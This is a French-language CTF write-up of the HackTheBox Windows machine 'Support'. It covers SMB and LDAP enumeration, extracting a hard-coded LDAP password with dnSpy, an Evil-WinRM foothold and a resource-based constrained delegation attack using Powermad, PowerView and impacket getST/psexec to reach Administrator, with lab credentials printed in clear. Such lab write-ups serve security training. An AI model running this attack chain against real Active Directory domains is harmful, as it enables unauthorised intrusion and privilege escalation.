---
description: >-
  Support HackTheBox Easy Windows machine writeup covering SMB enumeration, EXE Binary Analysis, Debugging with DNSpy, and Setting breakpoints and getting an LDAP password in clear text (DNSpy), with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Support HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/484" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* EXE Binary Analysis
* Debugging with DNSpy
* Setting breakpoints and getting an LDAP password in clear text (DNSpy)
* Kerberos User Enumeration (kerbrute)
* Ldap Enumeration (ldapsearch)
* Information Leakage
* Abusing Remote Management Users group (Evil-WinRM)
* SharpHound + BloodHound Enumeration
* Abusing Shared Support Accounts (GenericAll) (rbcd Attack) \[Resource Based Constrained Delegation]
* Resource Based Constrained Delegation Attack - Creating a Computer Object (powermad.ps1)
* Resource Based Constrained Delegation Attack - PowerView.ps1
* Resource Based Constrained Delegation Attack - Getting the impersonated service ticket (getST.py)
* Using the ticket to gain Administrator access \[Privilege Escalation]
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="https://hacking-notes-jordan.gitbook.io/~gitbook/image?url=https:%2F%2F3892280740-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FOeqybfPyWliD6m1hbKa3%252Fuploads%252Fo2rnKrSfjXgEugmM3bpN%252Fimage.png%3Falt=media%26token=f926bbcb-20af-41c6-9325-7b565641549e&#x26;width=768&#x26;dpr=4&#x26;quality=100&#x26;sign=13a95f453743ff7d80a8a636b310fcf177817f872fc7fa53119ce971d2271c20" alt=""><figcaption></figcaption></figure>

#### **Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2136).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.174 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2137).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :** Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p88,135,139,389,445,464,593,636,3268,3269,5985,9389,49664,49667,49679,49757,53952 10.10.11.174 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2138).png" alt=""><figcaption></figcaption></figure>

## **Énumération DC:** <a href="#enumeration-et-exploitation" id="enumeration-et-exploitation"></a>

### Énumération smb:

Utilisation de CrackMapExec pour l'énumération SMB.

```bash
crackmapexec smb 10.10.11.174
```

<figure><img src="../../../.gitbook/assets/image (1549).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (1551).png" alt=""><figcaption></figcaption></figure>

### **Énumération Kerberos :**

Utilisation de Kerbrute pour l'enumeration des utilisateurs.

```bash
kerbrute userenum -d support.htb --dc 10.10.11.174 /usr/share/SecLists/Usernames/xato-net-10-million-usernames.txt
```

<figure><img src="../../../.gitbook/assets/image (2139).png" alt=""><figcaption></figcaption></figure>

### **Exploration des partages réseau :**

Recherche de dossiers partagés dans le réseau.

```bash
smbmap -H 10.10.11.174 -u none
```

<figure><img src="../../../.gitbook/assets/image (1552).png" alt=""><figcaption></figcaption></figure>

```bash
smbclient //10.10.11.174/support-tools -N
```

<figure><img src="../../../.gitbook/assets/image (1553).png" alt=""><figcaption></figcaption></figure>

Nous découvrons un fichier zip intéressant intitulé "UserInfo-exe-zip". Pour procéder, nous utilisons la commande `get` pour le télécharger sur notre machine.

<figure><img src="../../../.gitbook/assets/image (1554).png" alt=""><figcaption></figcaption></figure>

### **Analyse de fichier binaire Windows :**

Nous allons lancer un exécutable Windows sur une machine équipée de Windows.

pour cela il faudra:

1. Transférer l'archive ZIP

<figure><img src="../../../.gitbook/assets/image (1532).png" alt=""><figcaption></figcaption></figure>

2. Migration de la configuration VPN
3. Configuration `/etc/hosts`

<figure><img src="../../../.gitbook/assets/image (1533).png" alt=""><figcaption></figcaption></figure>

Pour exécuter le binaire et identifier tous les utilisateurs valides, il suffit de saisir la commande suivante

```bash
.\UserInfo.exe find -first * -last *
```

#### Ce binaire va nous permettre d'énumérer les utilisateurs.

<figure><img src="../../../.gitbook/assets/image (1534).png" alt=""><figcaption></figcaption></figure>

#### Analyse du fichier binaire Windows téléchargé avec DNspy.

{% embed url="https://github.com/dnSpy/dnSpy" %}

<figure><img src="../../../.gitbook/assets/image (1535).png" alt=""><figcaption></figcaption></figure>

### **Extraction d'un mot de passe en clair :**

Utilisation de DNspy pour extraire un mot de passe en clair à partir d'un binaire Windows.

<figure><img src="../../../.gitbook/assets/image (1537).png" alt=""><figcaption></figcaption></figure>

Nous allons exécuter le programme, mais nous ferons une pause uniquement dans la section où le texte est clair.

<figure><img src="../../../.gitbook/assets/image (1538).png" alt=""><figcaption></figcaption></figure>

Voici le mot de passe LDAP:

<figure><img src="../../../.gitbook/assets/image (1539).png" alt=""><figcaption></figcaption></figure>

### **Vérification du mot de passe LDAP :**

Vérification du mot de passe extrait avec CrackMapExec.

```bash
crackmapexec smb 10.10.11.174 -u 'ldap' -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz'
```

<figure><img src="../../../.gitbook/assets/image (1540).png" alt=""><figcaption></figcaption></figure>

### Énumération du domaine:

```bash
rpcclient -U 'ldap%nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' 10.10.11.174
```

#### Utilisateurs du domaine:

```
enumdomusers
```

<figure><img src="../../../.gitbook/assets/image (1541).png" alt=""><figcaption></figcaption></figure>

#### Groupes du domaine:

```bash
enumdomgroups
```

<figure><img src="../../../.gitbook/assets/image (1543).png" alt=""><figcaption></figcaption></figure>

#### Description des users:

```bash
querydispinfo
```

<figure><img src="../../../.gitbook/assets/image (1544).png" alt=""><figcaption></figcaption></figure>

#### Insertion de tous les utilisateurs valides du domaine dans un fichier.

```bash
rpcclient -U 'ldap%nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' 10.10.11.174 -c 'enumdomusers' | grep -oP '\[.*?\]' | grep -v 0x |tr -d '[]'
```

<figure><img src="../../../.gitbook/assets/image (1545).png" alt=""><figcaption></figcaption></figure>

#### Nous allons maintenant vérifier si le mot de passe LDAP est réutilisé pour l'un des utilisateurs suivants :

```bash
crackmapexec smb 10.10.11.174 -u users -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' --continue-on-success
```

Cependant, cela ne fonctionne pas.

<figure><img src="../../../.gitbook/assets/image (1546).png" alt=""><figcaption></figcaption></figure>

### **Énumération LDAP :**

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-ldap" %}

#### Utilisation de la recherche LDAP pour l'énumération d'informations.

```bash
ldapsearch -x -H ldap://10.10.11.174 -D 'support.htb\ldap' -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=<1_SUBDOMAIN>,DC=<TLD>"
```

#### De nombreuses données sont disponibles, cependant, en appliquant un filtre sur l'information concernant le chant, on découvre un mot de passe destiné à l'utilisateur support.

```bash
ldapsearch -x -H ldap://10.10.11.174 -D 'ldap@support.htb' -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb" | grep -i "info:" -B 20
```

<figure><img src="../../../.gitbook/assets/image (1547).png" alt=""><figcaption></figcaption></figure>

## **Exploitation:**

#### Utiliser CrackMapExec pour confirmer la validité du mot de passe associé au compte support.

```bash
crackmapexec smb 10.10.11.174 -u 'support' -p 'Ironside47pleasure40Watchful'
```

Cet utilisateur fait partie du groupe d'utilisateurs de gestion à distance, ce qui nous permet de nous connecter via Windows Remote Management (WinRM).

```bash
evil-winrm -i 10.10.11.174 -u 'support' -p 'Ironside47pleasure40Watchful'
```

### **Utilisation de l'outil Evil-WinRM :**

Connexion au système cible via Evil-WinRM en utilisant les informations d'identification obtenues.

<figure><img src="../../../.gitbook/assets/image (1548).png" alt=""><figcaption></figcaption></figure>

## Élévation de privilége: <a href="#elevation-de-privilege" id="elevation-de-privilege"></a>

### **Examen des privilèges actuels :**<br>

Utilisation de la commande `whoami /priv` pour vérifier les privilèges de l'utilisateur, sans succès.<br>

<figure><img src="../../../.gitbook/assets/image (2140).png" alt=""><figcaption></figcaption></figure>

### **Analyse des groupes d'appartenance :**

Utilisation de la commande `net user support` pour inspecter les groupes auxquels l'utilisateur appartient.

Découverte d'un groupe apparemment rare, "shared support accounts".

<figure><img src="../../../.gitbook/assets/image (2141).png" alt=""><figcaption></figcaption></figure>

### **Utilisation de BloodHound pour l'analyse de privilèges :**

#### Utilisation de l'outil BloodHound pour cartographier les relations d'accès.

{% embed url="https://github.com/BloodHoundAD/SharpHound" %}

<figure><img src="../../../.gitbook/assets/image (2142).png" alt=""><figcaption></figcaption></figure>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2143).png" alt=""><figcaption></figcaption></figure></div>

### **Exécution de SharpHound pour l'analyse complémentaire :**

Utilisation de SharpHound, outil complémentaire à BloodHound, pour collecter des données supplémentaires sur les relations d'accès.

```powershell
.\SharpHound.exe -c All
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2144).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (2145).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Resource Based Constrained Delegation Attack:

{% embed url="https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/resource-based-constrained-delegation" %}

### **Identification de la vulnérabilité Resource Based Constrained Delegation Attack :**

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2146).png" alt=""><figcaption></figcaption></figure></div>

#### Déploiement du script Powermad pour la création d'un compte machine.

{% embed url="https://github.com/Kevin-Robertson/Powermad/blob/master/Powermad.ps1" %}

```powershell
upload Powemad.ps1
Import-Module .\Powermad.ps1
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

#### Utilisation de PowerView pour vérifier la création du compte machine.

{% embed url="https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1" %}

```powershell
upload PowerView.ps1
Import-Module .\PowerView.ps1
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2147).png" alt=""><figcaption></figcaption></figure></div>

#### Définition des autorisations pour le compte machine à l'aide de commandes PowerShell.

```powershell
$ComputerSid = Get-DomainComputer SERVICEA -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer dc | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
```

#### Avec cette commande, on vérifie si toute la procédure 'Get-DomainComputer dc' fonctionne en utilisant les propriétés 'msds-allowedtoactonbehalfofotheridentity'.'

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2148).png" alt=""><figcaption></figcaption></figure></div>

### **Exploitation de la vulnérabilité**

#### Utilisation de l'outil Impacket pour exécuter la commande `getST` afin d'obtenir un ticket TGT impersonnant l'utilisateur Administrator.

```bash
impacket-getST -spn cifs/dc.support.htb -impersonate Administrator -dc-ip 10.10.11.174 support.htb/SERVICEA$:123456
```

<figure><img src="../../../.gitbook/assets/image (2149).png" alt=""><figcaption></figcaption></figure>

#### Configuration de l'environnement pour l'utilisateur Administrateur en exportant la variable `KRB5CCNAME et connexion`au système cible à l'aide de l'outil `psexec` d'Impacket.<br>

```bash
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k dc.support.htb
```

<figure><img src="../../../.gitbook/assets/image (2150).png" alt=""><figcaption></figcaption></figure>

### Flag finale :)

<figure><img src="../../../.gitbook/assets/image (2151).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1414).png" alt="" width="563"><figcaption></figcaption></figure>
